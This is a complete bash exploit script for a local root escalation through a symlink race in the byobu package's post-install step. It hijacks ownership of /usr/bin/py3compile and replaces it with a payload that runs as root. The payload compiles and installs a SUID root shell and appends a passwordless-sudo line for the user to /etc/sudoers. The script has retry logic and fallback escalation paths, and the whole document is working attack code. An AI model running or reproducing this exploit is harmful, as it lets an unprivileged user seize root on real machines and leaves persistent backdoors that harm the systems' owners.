#!/usr/bin/env bash
set -euo pipefail

# Byobu postinst TOCTOU symlink race → root code exec → SUID drop
#   1. Plant symlink in $SOCKETDIR/S-*/byobu/reload-required → target binary
#   2. Trigger dpkg-reconfigure byobu (postinst runs as root)
#   3. postinst touch_flag() does: chown --reference <our-dir> <symlink> chown follows symlink → target binary now owned by us
#   4. Overwrite target with payload 
#   5. postinst itself runs py3compile (line 58) → executes payload as root
#   6. Payload drops SUID shell

(( EUID != 0 )) || { printf 'Run as unprivileged user, not root.\n' >&2; exit 1; }

# ── [CONFIG] ─────────────────────────────────────────────────

target=/usr/bin/py3compile
suid_bin="$PWD/rootshell"
run_id="$$-$(date +%s)"

if [ -r /etc/byobu/socketdir ]; then
    . /etc/byobu/socketdir
fi
SOCKETDIR="${SOCKETDIR:-/var/run/screen}"

printf 'SOCKETDIR=%s\n' "$SOCKETDIR"
[[ -d "$SOCKETDIR" ]] || { printf 'SOCKETDIR %s does not exist\n' "$SOCKETDIR" >&2; exit 1; }
[[ -x "$target" ]] || { printf 'Target %s not found/executable\n' "$target" >&2; exit 1; }

# Figure out how to trigger dpkg-reconfigure
trigger_cmd=""
if sudo -n dpkg-reconfigure --help &>/dev/null 2>&1; then
    trigger_cmd="sudo dpkg-reconfigure -fnoninteractive byobu"
elif sudo -l 2>/dev/null | grep -qE 'dpkg-reconfigure|ALL'; then
    trigger_cmd="sudo dpkg-reconfigure -fnoninteractive byobu"
elif sudo -l 2>/dev/null | grep -qE 'apt|dpkg'; then
    trigger_cmd="sudo apt-get install --reinstall -y byobu"
fi

if [[ -z "$trigger_cmd" ]]; then
    printf 'Cannot find a way to trigger dpkg-reconfigure as root.\n' >&2
    sudo -l 2>/dev/null || true
    exit 1
fi
printf 'TRIGGER: %s\n' "$trigger_cmd"

# ── [PREP] ─────────────────────────────────────────────────
# pre-compile SUID shell, plant trap       

printf '\n=== PART 1: PREP ===\n'

suid_src=$(mktemp /tmp/byobu-suid-XXXXXX.c)
suid_compiled=$(mktemp /tmp/byobu-suid-XXXXXX)
cat > "$suid_src" <<'SUID_C'
#include <unistd.h>
int main(void) {
    setuid(0); setgid(0);
    char *argv[] = { "sh", NULL };
    execve("/bin/sh", argv, NULL);
    return 1;
}
SUID_C
gcc -o "$suid_compiled" "$suid_src" -static 2>/dev/null \
    || gcc -o "$suid_compiled" "$suid_src" \
    || cc -o "$suid_compiled" "$suid_src"
printf 'SUID binary pre-compiled: %s\n' "$suid_compiled"

# Trap dir — use S-00 so it sorts early in the S-* glob
trap_dir="$SOCKETDIR/S-00-$run_id"
mkdir -p "$trap_dir/byobu"
ln -sf "$target" "$trap_dir/byobu/reload-required"

# Padding dirs sort AFTER trap dir to slow the loop between our chown and py3compile.
# S-00 (trap) < S-zz (padding) in glob order — padding buys us time.
for n in $(seq -w 1 500); do
    d="$SOCKETDIR/S-zz${n}-${run_id}"
    mkdir -p "$d/byobu"
    touch "$d/byobu/reload-required"
done

printf 'USER=%s UID=%s\n' "$(id -un)" "$(id -u)"
printf 'TARGET=%s\n' "$(stat -c '%U:%G %a %n' "$target")"
printf 'SYMLINK=%s/byobu/reload-required -> %s\n' "$trap_dir" "$target"
printf 'PADDING_DIRS=500 (S-zz*, sort after trap)\n'

cleanup() {
    find "$SOCKETDIR" -maxdepth 1 -type d -name "S-00-$run_id" -exec rm -rf {} + 2>/dev/null || true
    find "$SOCKETDIR" -maxdepth 1 -type d -name "S-zz*-$run_id" -exec rm -rf {} + 2>/dev/null || true
    rm -f "$suid_src" "$suid_compiled" 2>/dev/null || true
}
trap cleanup EXIT

# ── [RACE] ─────────────────────────────────────────────────
# background poll/swap, foreground trigger

printf '\n=== PART 2: RACE ===\n'

# Find a suid-capable mount for the shell (avoid nosuid on /tmp, /home, etc.)
suid_mount=""
for candidate in /usr/local/bin /var/tmp /opt /usr/bin; do
    mp=$(df -P "$candidate" 2>/dev/null | tail -1 | awk '{print $NF}')
    if [ -n "$mp" ] && ! mount | grep " on $mp " | grep -q nosuid; then
        if [ -w "$candidate" ] || [ "$(stat -c %u "$candidate")" = "0" ]; then
            suid_mount="$candidate"
            break
        fi
    fi
done
# The payload runs AS ROOT so it can write anywhere — put it on a suid-capable fs
suid_drop="${suid_mount:-/usr/local/bin}/rootshell-$run_id"
printf 'SUID drop target: %s\n' "$suid_drop"

# Payload: runs as root via py3compile. Three independent escalation paths:
#   1. SUID shell on a non-nosuid filesystem
#   2. Passwordless sudo entry for our user
#   3. Append our user to /etc/sudoers (backup plan)

payload=$(mktemp /tmp/byobu-payload-XXXXXX)
cat > "$payload" <<PAYLOAD
#!/bin/sh
# Path 1: SUID shell on a real filesystem
cp '$suid_compiled' '$suid_drop'
chown root:root '$suid_drop'
chmod 4755 '$suid_drop'
# Path 2: sudoers entry (works even if everything is nosuid)
if ! grep -q '^$(id -un) ' /etc/sudoers 2>/dev/null; then
    printf '$(id -un) ALL=(ALL) NOPASSWD: ALL\n' >> /etc/sudoers
fi
# Signal that payload ran
touch '$suid_bin.done'
PAYLOAD
chmod 0755 "$payload"

race_won=false

for attempt in $(seq 1 10); do
    printf 'Attempt %d: ' "$attempt"

    # Re-plant symlink in case postinst replaced it
    ln -sf "$target" "$trap_dir/byobu/reload-required"

    # Background: poll for ownership change, then swap payload in
    (
        deadline=$((SECONDS + 30))
        while [[ $(stat -c %u "$target" 2>/dev/null) -ne $(id -u) ]]; do
            (( SECONDS < deadline )) || exit 1
            sleep 0.001
        done
        # Target is ours — overwrite with payload
        cat "$payload" > "$target"
        chmod 0755 "$target"
    ) &
    poll_pid=$!

    # Foreground: trigger dpkg-reconfigure (needs tty for sudo)
    $trigger_cmd 2>/dev/null || true

    wait "$poll_pid" 2>/dev/null
    poll_rc=$?

    if [[ -f "$suid_bin.done" ]]; then
        printf 'payload executed as root!\n'
        race_won=true
        break
    fi

    if (( poll_rc == 0 )); then
        # chown won but py3compile already ran before our swap landed
        printf 'chown won, re-triggering for execution...\n'
        cat "$payload" > "$target"
        chmod 0755 "$target"
        $trigger_cmd 2>/dev/null || true
        if [[ -f "$suid_bin.done" ]]; then
            printf 'payload executed on re-trigger!\n'
            race_won=true
            break
        fi
    else
        printf 'chown not won, retrying...\n'
    fi
done

rm -f "$payload"

# ── [IMPACT]─────────────────────────────────────────────────
# verify SUID root shell   

printf '\n=== PART 3: IMPACT ===\n'

if ! $race_won; then
    printf 'Race not won after 10 attempts.\n'
    stat -c '%U:%G %a %n' "$target" 2>/dev/null || true
    exit 1
fi

# Check SUID shell
if [[ -f "$suid_drop" ]] && [[ "$(stat -c %a "$suid_drop")" == "4755" ]]; then
    printf 'SUID shell landed: %s\n' "$(stat -c '%U:%G %a %n' "$suid_drop")"
    printf '\n$ %s -c id\n' "$suid_drop"
    "$suid_drop" -c 'id'
    # Copy to cwd for convenience
    cp "$suid_drop" "$suid_bin" 2>/dev/null || ln -sf "$suid_drop" "$suid_bin"
    printf '\nRoot shell: %s\n' "$suid_drop"
# Check sudoers path
elif sudo -n id 2>/dev/null | grep -q 'uid=0'; then
    printf 'SUID was nosuid — but sudoers entry landed.\n'
    printf '\n$ sudo id\n'
    sudo id
    printf '\n$ sudo -i\n'
    printf 'You have passwordless sudo. Run: sudo -i\n'
else
    printf 'Payload ran as root but neither SUID nor sudoers stuck.\n'
    printf 'Manual check:\n'
    ls -la "$suid_drop" 2>/dev/null || true
    sudo -l 2>/dev/null || true
    mount | grep nosuid || true
fi
           
